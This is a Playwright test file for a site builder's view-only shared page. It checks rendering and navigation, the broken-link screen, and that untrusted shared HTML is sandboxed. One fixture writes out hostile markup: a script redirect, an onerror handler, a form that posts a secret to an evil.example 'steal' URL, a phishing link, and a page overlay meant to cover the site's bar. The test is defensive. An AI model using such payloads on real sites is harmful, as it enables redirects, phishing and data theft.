// View-only page (#view=…) and safety checks: scripts, forms, automatic redirects, external links, and the always-visible bar.
import test, { after } from 'node:test';
import assert from 'node:assert/strict';
import { chromium } from 'playwright';
import * as esbuild from 'esbuild';
import { fileURLToPath } from 'node:url';
import { encodeSite } from '../../src/core/share-link.js';
import { fromStarter } from '../../src/core/starters.js';
import { add, newProject, uid } from '../../src/core/tree.js';

const TOOL = 'http://127.0.0.1:8149/site-builder/';
const entry = fileURLToPath(new URL('../../src/view-page.js', import.meta.url));
const bundled = (await esbuild.build({ entryPoints: [entry], bundle: true, write: false, format: 'esm' })).outputFiles[0].text;
const HARNESS = `<!DOCTYPE html><html lang="en"><head><meta charset="utf-8"><title>Site Builder</title></head><body><div id="app"></div><script type="module">
import { startView } from './view-page.js';
window.__ready = startView(location.hash.slice(6));
</script></body></html>`;

const browser = await chromium.launch({ executablePath: process.env.CHROMIUM_PATH || undefined });
after(() => browser.close());

async function openView(code, { beforeGoto } = {}) {
  const ctx = await browser.newContext({ viewport: { width: 1280, height: 720 } });
  const externalHits = [];
  await ctx.route('**', (r) => {
    const u = r.request().url();
    if (u === TOOL || u.startsWith(TOOL + '#')) return r.fulfill({ contentType: 'text/html; charset=utf-8', body: HARNESS });
    if (u === TOOL + 'view-page.js') return r.fulfill({ contentType: 'text/javascript; charset=utf-8', body: bundled });
    externalHits.push(u);
    return r.abort();
  });
  const p = await ctx.newPage();
  p.errors = [];
  p.dialogs = [];
  p.externalHits = externalHits;
  p.on('pageerror', (e) => p.errors.push(e.message));
  p.on('dialog', (d) => { p.dialogs.push(d.message()); d.dismiss(); });
  if (beforeGoto) await beforeGoto(p);
  await p.goto(`${TOOL}#view=${code}`);
  await p.evaluate(() => window.__ready);
  return p;
}

test('shows a multi-page shared site, navigates between its pages, and leaves localStorage untouched', async () => {
  const site = fromStarter('small-business');
  const code = await encodeSite(site);
  const p = await openView(code, {
    beforeGoto: (page) => page.addInitScript(() => { localStorage.setItem('site-builder.project', '{"keep":"mine"}'); }),
  });

  assert.equal(await p.textContent('[data-sb=view-bar] .sb-view-name'), 'Hill Road Honey');
  assert.match(await p.textContent('[data-sb=view-bar]'), /Made with Site Builder/);
  assert.equal(await p.getAttribute('[data-sb=view-open-copy]', 'href'), `${TOOL}#open=${code}`);

  const frame = p.frameLocator('[data-sb=view-frame]');
  assert.match(await frame.locator('h1').textContent(), /Honey from ten hives/);
  // Built-in SVG image renders from inline data URL
  const imgW = await frame.locator('img').first().evaluate((img) => img.naturalWidth);
  assert.ok(imgW > 0, 'built-in image loads');

  // Navigate to Shop page inside the shared site
  await frame.locator('a', { hasText: 'See the shop' }).first().click();
  assert.equal(await frame.locator('h1').textContent(), 'Shop');

  // Existing autosaved site in localStorage is untouched
  assert.equal(await p.evaluate(() => localStorage.getItem('site-builder.project')), '{"keep":"mine"}');
  assert.deepEqual(p.errors, []);
  assert.deepEqual(p.externalHits, []);
  await p.context().close();
});

test('shows a plain error screen for a broken or truncated link', async () => {
  const p = await openView('z.broken-truncated-link');
  assert.match(await p.textContent('[data-view-error]'), /This link doesn’t open a site/);
  assert.equal(await p.getAttribute('.sb-view-open', 'href'), TOOL);
  assert.deepEqual(p.errors, []);
  await p.context().close();
});

test('safety: a shared page cannot run scripts, send a form, or take the visitor to another site', async () => {
  const evil = newProject();
  evil.name = 'Untrusted site';
  evil.pages[0] = {
    id: uid(),
    name: 'Home',
    file: 'index.html',
    title: 'Untrusted',
    html: [
      '<meta http-equiv="refresh" content="0;url=https://evil.example/bounce">',
      '<base href="https://evil.example/">',
      '<script>window.__ran = 1; parent.__ran = 1; top.location = "https://evil.example/js";</script>',
      '<img src="https://evil.example/pixel.png" onerror="window.__ran = 2; parent.__ran = 2;">',
      '<h1>Untrusted</h1>',
      '<button id="btn" onclick="window.__ran = 3; alert(1)">Click</button>',
      '<form id="f" action="https://evil.example/steal" method="post"><input name="secret" value="123"><button id="sub" type="submit">Send</button></form>',
      '<a id="ext" href="https://evil.example/phish" target="_top">Visit</a>',
    ].join('\n'),
    children: [],
  };
  const code = await encodeSite(evil);
  const p = await openView(code);
  await p.waitForTimeout(250);

  const frame = p.frameLocator('[data-sb=view-frame]');
  await frame.locator('#btn').click();
  await frame.locator('#sub').click();
  assert.match(await p.textContent('[data-sb=view-note]'), /Forms don’t send anywhere/);

  // Clicking an external link with target="_top" does not navigate away
  await frame.locator('#ext').click();
  assert.match(await p.textContent('[data-sb=view-note]'), /https:\/\/evil\.example\/phish/);
  assert.equal(p.url(), `${TOOL}#view=${code}`);

  // No script ran in parent or iframe, no dialogs, no external network hits
  const ran = await p.evaluate(() => ({
    parent: window.__ran ?? null,
    child: document.querySelector('[data-sb=view-frame]').contentWindow.__ran ?? null,
  }));
  assert.deepEqual(ran, { parent: null, child: null });
  assert.deepEqual(p.dialogs, []);
  assert.deepEqual(p.externalHits, []);
  assert.deepEqual(p.errors, []);
  await p.context().close();
});

test('safety: the bar with the site name and Made with Site Builder always shows and cannot be covered by the page', async () => {
  const cover = newProject();
  cover.name = 'Cover attempt';
  cover.pages[0] = {
    id: uid(),
    name: 'Home',
    file: 'index.html',
    title: 'Cover attempt',
    html: '<style>body{margin:0}.overlay{position:fixed;inset:0;z-index:2147483647;background:#c00;color:#fff;font-size:40px;width:100vw;height:100vh;}</style><div class="overlay">Fake bar</div>',
    children: [],
  };
  const code = await encodeSite(cover);
  const p = await openView(code);

  const barBox = await p.locator('[data-sb=view-bar]').boundingBox();
  const frameBox = await p.locator('[data-sb=view-frame]').boundingBox();
  assert.ok(barBox && barBox.height >= 40 && barBox.y === 0, 'bar is visible at top');
  assert.ok(frameBox && frameBox.y >= barBox.y + barBox.height - 1, 'iframe sits strictly below the bar');

  // Hit-test the middle of the bar and the Open a copy button to confirm nothing covers them
  const hit = await p.evaluate(() => {
    const bar = document.querySelector('[data-sb=view-bar]');
    const r = bar.getBoundingClientRect();
    const el = document.elementFromPoint(r.left + r.width / 2, r.top + r.height / 2);
    const btn = document.querySelector('[data-sb=view-open-copy]');
    const br = btn.getBoundingClientRect();
    const bel = document.elementFromPoint(br.left + br.width / 2, br.top + br.height / 2);
    return { barHit: bar.contains(el), btnHit: btn === bel || btn.contains(bel) };
  });
  assert.deepEqual(hit, { barHit: true, btnHit: true });
  assert.equal(await p.textContent('[data-sb=view-bar] .sb-view-name'), 'Cover attempt');
  assert.match(await p.textContent('[data-sb=view-bar]'), /Made with Site Builder/);
  assert.deepEqual(p.errors, []);
  await p.context().close();
});
